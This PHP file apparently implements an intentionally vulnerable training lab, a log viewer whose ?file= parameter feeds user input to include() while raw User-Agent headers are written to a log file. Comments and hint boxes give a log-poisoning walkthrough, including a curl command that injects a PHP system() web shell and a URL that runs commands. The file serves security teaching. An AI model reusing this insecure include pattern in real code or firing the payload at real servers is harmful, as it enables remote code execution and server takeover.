<?php
// Lab: RCE via Log Poisoning (LFI + User-Agent injection)
// Vulnerability chain:
//   1) Every request appends User-Agent to /tmp/logpanel_access.log
//   2) The ?file= parameter includes arbitrary files (LFI)
//   3) Inject PHP in User-Agent, then include the log file → RCE
//
// Walkthrough:
//   Step 1: Send: curl -H "User-Agent: <?php system(\$_GET['cmd']); ?>" https://logpanel.pwnedbox.site/
//   Step 2: Visit: ?file=/tmp/logpanel_access.log&cmd=id

$log_path = '/tmp/logpanel_access.log';

// Always log this request (User-Agent goes straight into the log)
$ua      = $_SERVER['HTTP_USER_AGENT'] ?? '-';
$ip      = $_SERVER['REMOTE_ADDR'] ?? '-';
$uri     = $_SERVER['REQUEST_URI'] ?? '/';
$ts      = date('d/M/Y:H:i:s +0000');
$entry   = "[$ts] $ip \"GET $uri\" \"$ua\"\n";
@file_put_contents($log_path, $entry, FILE_APPEND | LOCK_EX);

$page_content = '';
$lfi_error    = '';
$active_tab   = $_GET['tab'] ?? 'overview';

// LFI: ?file= includes an arbitrary path
if (isset($_GET['file'])) {
    $file = $_GET['file'];
    if (file_exists($file) && is_readable($file)) {
        ob_start();
        include $file;
        $page_content = ob_get_clean();
    } else {
        // Try reading as plain text first
        $raw = @file_get_contents($file);
        if ($raw !== false) {
            $page_content = $raw;
        } else {
            $lfi_error = "Cannot read file: $file";
        }
    }
}

// Demo log data for the UI
$demo_logs = [
    ['ts' => '30/Nov/2026:05:00:01', 'ip' => '10.0.0.1',   'level' => 'INFO',  'msg' => 'Application started on port 8080'],
    ['ts' => '30/Nov/2026:05:01:14', 'ip' => '10.0.0.5',   'level' => 'INFO',  'msg' => 'GET /api/health 200 OK (12ms)'],
    ['ts' => '30/Nov/2026:05:02:30', 'ip' => '10.0.1.22',  'level' => 'WARN',  'msg' => 'High memory usage: 78%'],
    ['ts' => '30/Nov/2026:05:03:11', 'ip' => '10.0.0.5',   'level' => 'INFO',  'msg' => 'POST /api/deploy 201 Created (304ms)'],
    ['ts' => '30/Nov/2026:05:04:45', 'ip' => '10.0.1.100', 'level' => 'ERROR', 'msg' => 'DB connection timeout after 5000ms'],
    ['ts' => '30/Nov/2026:05:05:02', 'ip' => '10.0.0.5',   'level' => 'INFO',  'msg' => 'GET /api/metrics 200 OK (8ms)'],
    ['ts' => '30/Nov/2026:05:06:17', 'ip' => '10.0.1.22',  'level' => 'WARN',  'msg' => 'CPU spike: 91% for 3 seconds'],
    ['ts' => '30/Nov/2026:05:07:33', 'ip' => '10.0.0.5',   'level' => 'INFO',  'msg' => 'GET /api/status 200 OK (5ms)'],
];
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>LogStream — Log Management</title>
<link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css" rel="stylesheet">
<style>
:root {
    --bg-side: #0c1220;
    --bg-main: #0f1724;
    --bg-card: #162032;
    --bg-input: #0c1220;
    --border: #1e2d45;
    --text: #c9d8e8;
    --text-dim: #5f7a99;
    --accent: #38bdf8;
    --green: #4ade80;
    --yellow: #fbbf24;
    --red: #f87171;
    --radius: 7px;
}
* { margin:0; padding:0; box-sizing:border-box; }
body { font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',monospace; background:var(--bg-main); color:var(--text); display:flex; min-height:100vh; font-size:13px; }

.side { width:230px; background:var(--bg-side); border-right:1px solid var(--border); position:fixed; height:100vh; display:flex; flex-direction:column; }
.side-brand { padding:18px 16px; border-bottom:1px solid var(--border); font-weight:800; font-size:15px; display:flex; align-items:center; gap:8px; }
.side-brand i { color:var(--accent); }
.side-nav { list-style:none; padding:8px 0; }
.side-nav .grp { padding:12px 16px 4px; font-size:10px; color:var(--text-dim); letter-spacing:.8px; text-transform:uppercase; font-weight:600; }
.side-nav li a { display:flex; align-items:center; gap:10px; padding:8px 16px; color:var(--text-dim); text-decoration:none; font-size:12px; border-left:2px solid transparent; transition:all .15s; font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',sans-serif; }
.side-nav li a:hover { background:rgba(56,189,248,.06); color:var(--text); }
.side-nav li a.active { background:rgba(56,189,248,.1); color:var(--accent); border-left-color:var(--accent); }
.side-nav li a i { width:15px; text-align:center; }

.main { margin-left:230px; flex:1; }
.topbar { background:var(--bg-side); border-bottom:1px solid var(--border); height:50px; padding:0 20px; display:flex; align-items:center; gap:14px; }
.topbar h1 { font-size:14px; font-weight:600; flex:1; font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',sans-serif; }

.search-row { display:flex; gap:8px; padding:16px 20px; background:var(--bg-side); border-bottom:1px solid var(--border); }
.search-row input { flex:1; background:var(--bg-input); border:1px solid var(--border); color:var(--text); padding:8px 12px; border-radius:var(--radius); font-size:12px; outline:none; font-family:monospace; }
.search-row input:focus { border-color:var(--accent); }
.search-row input::placeholder { color:var(--text-dim); }
.btn { background:var(--accent); color:#0c1220; border:none; padding:8px 16px; border-radius:var(--radius); font-weight:700; font-size:12px; cursor:pointer; display:inline-flex; align-items:center; gap:6px; }
.btn:hover { opacity:.85; }

.content { padding:16px 20px; }

.log-table { width:100%; border-collapse:collapse; font-size:12px; }
.log-table th { padding:8px 10px; text-align:left; color:var(--text-dim); border-bottom:1px solid var(--border); font-weight:600; }
.log-table td { padding:7px 10px; border-bottom:1px solid rgba(30,45,69,.5); vertical-align:top; }
.log-table tr:hover td { background:rgba(56,189,248,.03); }
.level { display:inline-flex; align-items:center; gap:4px; border-radius:4px; padding:2px 7px; font-size:11px; font-weight:700; }
.level-info { background:rgba(56,189,248,.12); color:var(--accent); }
.level-warn { background:rgba(251,191,36,.1); color:var(--yellow); }
.level-error { background:rgba(248,113,113,.1); color:var(--red); }

.card { background:var(--bg-card); border:1px solid var(--border); border-radius:var(--radius); padding:16px; margin-bottom:16px; }
.card-hd { font-size:12px; font-weight:700; color:var(--text-dim); text-transform:uppercase; letter-spacing:.5px; margin-bottom:12px; display:flex; align-items:center; gap:8px; font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',sans-serif; }
.card-hd i { color:var(--accent); }

.output-box { background:#050d18; border:1px solid var(--border); border-radius:var(--radius); padding:14px; font-size:11.5px; color:var(--green); white-space:pre-wrap; word-break:break-all; min-height:60px; line-height:1.6; margin-top:10px; }
.output-box.error { color:var(--red); }

.hint { background:rgba(56,189,248,.05); border:1px solid rgba(56,189,248,.12); border-radius:var(--radius); padding:12px 14px; font-size:11.5px; color:var(--text-dim); line-height:1.7; margin-top:14px; font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',sans-serif; }
.hint strong { color:var(--accent); }
.hint code { background:rgba(255,255,255,.06); padding:1px 4px; border-radius:3px; font-family:monospace; }

@media(max-width:640px) { .side { display:none; } .main { margin-left:0; } }
</style>
</head>
<body>

<nav class="side">
    <div class="side-brand"><i class="fas fa-stream"></i> LogStream</div>
    <ul class="side-nav">
        <div class="grp">Application</div>
        <li><a href="?" class="<?= !isset($_GET['file']) ? 'active' : '' ?>"><i class="fas fa-th-large"></i> Overview</a></li>
        <li><a href="#"><i class="fas fa-bolt"></i> Live Tail</a></li>
        <li><a href="#"><i class="fas fa-bug"></i> Errors</a></li>
        <div class="grp">System Logs</div>
        <li><a href="?file=/var/log/apache2/error.log" class="<?= ($_GET['file'] ?? '') === '/var/log/apache2/error.log' ? 'active' : '' ?>"><i class="fas fa-server"></i> Apache Error</a></li>
        <li><a href="?file=/var/log/apache2/access.log" class="<?= ($_GET['file'] ?? '') === '/var/log/apache2/access.log' ? 'active' : '' ?>"><i class="fas fa-exchange-alt"></i> Apache Access</a></li>
        <li><a href="?file=/tmp/logpanel_access.log" class="<?= ($_GET['file'] ?? '') === '/tmp/logpanel_access.log' ? 'active' : '' ?>"><i class="fas fa-file-alt"></i> App Access Log</a></li>
        <div class="grp">Config</div>
        <li><a href="#"><i class="fas fa-cog"></i> Sources</a></li>
        <li><a href="#"><i class="fas fa-bell"></i> Alerts</a></li>
    </ul>
</nav>

<div class="main">
    <div class="topbar">
        <h1><i class="fas fa-stream" style="color:var(--accent);margin-right:6px;"></i> Log Viewer</h1>
        <span style="font-size:11px;color:var(--text-dim);"><?= htmlspecialchars($_GET['file'] ?? 'Application Overview', ENT_QUOTES) ?></span>
    </div>

    <?php if (isset($_GET['file'])): ?>
        <!-- LFI mode: render the included file content -->
        <div class="search-row">
            <input type="text" id="file-path" value="<?= htmlspecialchars($_GET['file'], ENT_QUOTES) ?>" style="flex:3;">
            <input type="text" id="cmd-param" placeholder="?cmd= (append to URL)" value="<?= htmlspecialchars($_GET['cmd'] ?? '', ENT_QUOTES) ?>" style="flex:1;">
            <button class="btn" onclick="window.location='?file='+document.getElementById('file-path').value+'&cmd='+document.getElementById('cmd-param').value">
                <i class="fas fa-folder-open"></i> Load
            </button>
        </div>
        <div class="content">
            <?php if ($lfi_error): ?>
                <div class="output-box error"><?= htmlspecialchars($lfi_error) ?></div>
            <?php elseif ($page_content !== ''): ?>
                <div class="output-box"><?= htmlspecialchars($page_content) ?></div>
            <?php else: ?>
                <div class="output-box" style="color:var(--text-dim);font-style:italic;">(empty file)</div>
            <?php endif; ?>

            <div class="hint">
                <strong>How this works:</strong> The <code>?file=</code> parameter is passed directly to PHP's <code>include()</code>.
                Any file readable by the web server can be loaded — including system logs at <code>/tmp/logpanel_access.log</code>.<br><br>
                <strong>Log poisoning chain:</strong><br>
                1. Every request to this page appends your <code>User-Agent</code> header to <code>/tmp/logpanel_access.log</code>.<br>
                2. If your User-Agent contains PHP code (e.g. <code>&lt;?php system($_GET['cmd']); ?&gt;</code>), it gets written raw into the log.<br>
                3. When the log is <code>include()</code>d, the PHP executes — completing the RCE chain.
            </div>
        </div>

    <?php else: ?>
        <!-- Default overview -->
        <div class="content">
            <div class="card">
                <div class="card-hd"><i class="fas fa-history"></i> Application Events</div>
                <table class="log-table">
                    <thead><tr><th>Timestamp</th><th>Source IP</th><th>Level</th><th>Message</th></tr></thead>
                    <tbody>
                        <?php foreach ($demo_logs as $log): ?>
                            <tr>
                                <td style="color:var(--text-dim);white-space:nowrap;"><?= $log['ts'] ?></td>
                                <td style="color:var(--text-dim);"><?= $log['ip'] ?></td>
                                <td><span class="level level-<?= strtolower($log['level']) ?>"><?= $log['level'] ?></span></td>
                                <td><?= htmlspecialchars($log['msg']) ?></td>
                            </tr>
                        <?php endforeach; ?>
                    </tbody>
                </table>
            </div>

            <div class="hint">
                <strong>Hint:</strong> Use the sidebar to browse system log files. The <code>?file=</code> parameter accepts any file path.
                Try viewing <code>/tmp/logpanel_access.log</code> — this application writes every request's User-Agent there.
            </div>
        </div>
    <?php endif; ?>
</div>

</body>
</html>
